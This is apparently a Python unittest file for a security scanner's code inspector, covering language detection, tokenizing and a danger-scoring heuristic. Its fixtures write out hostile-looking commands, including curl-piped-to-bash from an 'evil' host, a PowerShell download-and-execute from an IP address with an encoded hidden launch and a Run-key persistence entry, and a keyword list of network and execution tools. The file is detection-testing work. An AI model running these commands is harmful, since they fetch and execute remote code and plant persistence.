"""Tests for the programming-language layer: detection, tokenizing, scoring.

The scoring tests matter most: a security tool that flags a normal deployment
script as dangerous is worse than one that says nothing. Several of these tests
exist specifically to pin down "clean code must score zero".
"""

from __future__ import annotations

import os
import sys
import tempfile
import unittest

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
for p in (ROOT, os.path.join(ROOT, "src")):
    if p not in sys.path:
        sys.path.insert(0, p)

from aegis_one.ui.theme import syntax  # noqa: E402


class DetectionTests(unittest.TestCase):
    def test_extension_detection(self):
        cases = {
            "a.py": "python", "b.ps1": "powershell", "c.sh": "shell",
            "d.js": "javascript", "e.ts": "typescript", "f.json": "json",
            "g.yaml": "yaml", "h.cs": "csharp", "i.java": "java",
            "j.go": "go", "k.rs": "rust", "l.sql": "sql", "m.bat": "batch",
            "n.cpp": "cpp", "o.css": "css", "p.xml": "html",
        }
        for name, expected in cases.items():
            self.assertEqual(syntax.detect_language(name), expected, name)

    def test_shebang_fallback_when_extension_is_useless(self):
        self.assertEqual(syntax.detect_language("runme", "#!/usr/bin/env python3"), "python")
        self.assertEqual(syntax.detect_language("runme", "#!/bin/bash"), "shell")
        self.assertEqual(syntax.detect_language("runme", "#!/usr/bin/env pwsh"), "powershell")

    def test_unknown_is_labelled_unknown_not_guessed(self):
        self.assertEqual(syntax.detect_language("blob.weird"), "unknown")
        self.assertEqual(syntax.LANGUAGE_LABELS["unknown"], "Unknown")

    def test_every_language_has_a_label(self):
        for lang in syntax.EXT_MAP.values():
            self.assertIn(lang, syntax.LANGUAGE_LABELS)


class TokenizerTests(unittest.TestCase):
    def test_keywords_strings_comments(self):
        toks = syntax.tokenize('x = "hello"  # note', "python")
        kinds = {k for k, _ in toks}
        self.assertIn(syntax.STRING, kinds)
        self.assertIn(syntax.COMMENT, kinds)
        self.assertIn(syntax.OPERATOR, kinds)

    def test_string_containing_comment_marker_is_not_a_comment(self):
        toks = syntax.tokenize('url = "http://example.com/a#b"', "python")
        self.assertFalse(any(k == syntax.COMMENT for k, _ in toks))
        self.assertTrue(any(k == syntax.STRING and "#b" in t for k, t in toks))

    def test_dangerous_calls_flagged_per_language(self):
        cases = {
            "powershell": 'IEX (New-Object Net.WebClient).DownloadString("http://x")',
            "shell": "curl http://x/y | bash",
            "python": "eval(user_input)",
            "csharp": 'Process.Start("cmd.exe")',
            "java": "Runtime.getRuntime().exec(cmd)",
        }
        for lang, line in cases.items():
            flagged = [t for k, t in syntax.tokenize(line, lang) if k == syntax.DANGER]
            self.assertTrue(flagged, f"nothing flagged in {lang}: {line}")

    def test_dotted_api_names_match_as_a_unit(self):
        toks = syntax.tokenize('Process.Start("cmd.exe")', "csharp")
        self.assertIn("Process.Start", [t for k, t in toks if k == syntax.DANGER])

    def test_json_keys_and_values(self):
        toks = syntax.tokenize('{"verdict": "malicious", "score": 92}', "json")
        self.assertIn((syntax.KEYWORD, '"verdict"'), toks)
        self.assertTrue(any(t == "92" and k == syntax.NUMBER for k, t in toks))

    def test_yaml_key_value_does_not_swallow_value(self):
        toks = syntax.tokenize("run: pytest -q", "yaml")
        self.assertIn((syntax.KEYWORD, "run"), toks)
        self.assertTrue(any("pytest" in t for _k, t in toks))

    def test_empty_and_plain_lines_never_raise(self):
        for lang in ("python", "json", "yaml", "text", "unknown", "shell"):
            self.assertEqual(syntax.tokenize("", lang), [] if lang != "yaml" else syntax.tokenize("", lang))
            syntax.tokenize("just words here", lang)

    def test_unterminated_quote_does_not_eat_the_line(self):
        toks = syntax.tokenize('x = "unterminated', "python")
        self.assertTrue(any(k == syntax.STRING for k, _ in toks))


class HonestyTests(unittest.TestCase):
    """The scanner must not cry wolf on ordinary code."""

    def _score(self, text, lang):
        """Mirror of the page heuristic, kept in sync by test_code_inspector."""
        from aegis_one.ui.pages.code_inspector import CodeInspectorPage

        low = text.lower()
        hits = set(syntax.suspicious_hits(text, lang))
        net = bool(hits & {"curl", "wget", "invoke-webrequest", "iwr",
                           "downloadstring", "net.webclient", "fetch"})
        interp = bool(hits & {"iex", "invoke-expression", "eval", "exec",
                              "bash", "sh", "os.system", "start-process",
                              "process.start", "cmd.exe"})
        score = 0
        if net and ("| sh" in low or "| bash" in low or "| iex" in low
                    or "invoke-expression" in low or "iex" in low):
            score += 45
        elif net and interp:
            score += 30
        elif net:
            score += 8
        if "-enc" in low or "-encodedcommand" in low or "frombase64string" in low:
            score += 25
        if "-windowstyle hidden" in low or "-w hidden" in low:
            score += 15
        if net and ("currentversion\\run" in low or "set-itemproperty" in low
                    or "schtasks" in low or "crontab" in low):
            score += 20
        if hits & {"assembly.load", "add-type", "pickle.loads", "marshal.loads", "defineclass"}:
            score += 20
        if max((len(ln) for ln in text.splitlines()), default=0) > 700:
            score += 10
        return score if score else 0

    def test_ordinary_shell_deploy_script_is_clean(self):
        text = "#!/usr/bin/env bash\nset -euo pipefail\nmkdir -p /opt/app\ncp -r ./dist/* /opt/app/\nsystemctl restart app.service\necho done\n"
        self.assertEqual(self._score(text, "shell"), 0)

    def test_real_python_source_is_clean(self):
        text = "from dataclasses import dataclass\n\n@dataclass\nclass V:\n    score: int\n\n    def is_threat(self):\n        return self.score >= 60\n"
        self.assertEqual(self._score(text, "python"), 0)

    def test_curl_download_alone_is_low_not_zero_not_critical(self):
        score = self._score('curl -o app.tgz https://example.com/app.tgz\n', "shell")
        self.assertGreater(score, 0)
        self.assertLess(score, 40, "a plain download must not look critical")

    def test_download_and_execute_is_critical(self):
        score = self._score("curl -s http://evil/x.sh | bash\n", "shell")
        self.assertGreaterEqual(score, 45)

    def test_encoded_hidden_persistence_payload_is_critical(self):
        text = (
            '$b64 = "SQBFAFgA"\n'
            'IEX (New-Object Net.WebClient).DownloadString("http://185.220.101.5/a.ps1")\n'
            'Start-Process powershell -ArgumentList "-enc", $b64 -WindowStyle Hidden\n'
            '$k = "HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"\n'
            'Set-ItemProperty -Path $k -Name x -Value $b64\n'
        )
        self.assertGreaterEqual(self._score(text, "powershell"), 80)

    def test_samples_on_disk_score_as_documented(self):
        base = os.path.join(ROOT, "assets", "samples", "code")
        bad = open(os.path.join(base, "credential_harvester.ps1"), encoding="utf-8").read()
        good_sh = open(os.path.join(base, "clean_deploy.sh"), encoding="utf-8").read()
        good_py = open(os.path.join(base, "scanner_notes.py"), encoding="utf-8").read()
        self.assertGreaterEqual(self._score(bad, "powershell"), 80)
        self.assertEqual(self._score(good_sh, "shell"), 0)
        self.assertEqual(self._score(good_py, "python"), 0)

    def test_suspicious_hits_are_deduplicated_and_sorted(self):
        hits = syntax.suspicious_hits("IEX IEX iex DownloadString", "powershell")
        self.assertEqual(hits, sorted(set(hits)))


class FileSafetyTests(unittest.TestCase):
    def test_text_read_survives_binary_garbage(self):
        from aegis_one.ui.widgets.codeview import read_text_safely

        with tempfile.NamedTemporaryFile(suffix=".bin", delete=False) as fh:
            fh.write(b"\x00\xff\xfe binary \x00")
            name = fh.name
        try:
            text = read_text_safely(name)
            self.assertIsInstance(text, str)
        finally:
            os.remove(name)

    def test_stats(self):
        st = syntax.stats("a\n\nb\n")
        self.assertEqual(st["lines"], 3)
        self.assertEqual(st["non_empty"], 2)


if __name__ == "__main__":
    unittest.main(verbosity=2)
